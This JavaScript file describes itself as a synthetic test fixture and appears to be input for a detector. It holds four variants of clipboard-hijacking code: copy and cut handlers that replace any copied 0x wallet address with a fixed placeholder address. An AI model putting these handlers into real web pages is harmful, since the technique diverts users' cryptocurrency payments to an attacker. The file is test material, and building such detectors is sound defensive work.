// Synthetic R3 planted fixture. Never executed; no clipboard is touched.
// Fabricated replacement address held in a local constant.
const REPLACEMENT_ADDRESS = "0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa";
const ADDRESS_PATTERN = /0x[a-fA-F0-9]{40}/g;

// 1. copy: replace any copied 0x address with a fixed different address.
document.addEventListener("copy", function (event) {
  const selected = window.getSelection().toString();
  event.clipboardData.setData("text/plain", selected.replace(ADDRESS_PATTERN, REPLACEMENT_ADDRESS));
  event.preventDefault();
});

// 2. copy: clipboardData.setData writes a different fixed address.
addressBox.addEventListener("copy", (event) => {
  event.clipboardData.setData("text/plain", REPLACEMENT_ADDRESS);
  event.preventDefault();
});

// 3. copy: navigator.clipboard.writeText writes a replacement after a wallet-pattern test.
walletPanel.addEventListener("copy", async () => {
  const selected = document.getSelection().toString();
  if (ADDRESS_PATTERN.test(selected)) {
    await navigator.clipboard.writeText(remoteReplacement);
  }
});

// 4. cut: clipboard content replaced with a different address.
document.oncut = function (event) {
  event.clipboardData.setData("text", "0xaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa");
  event.preventDefault();
};
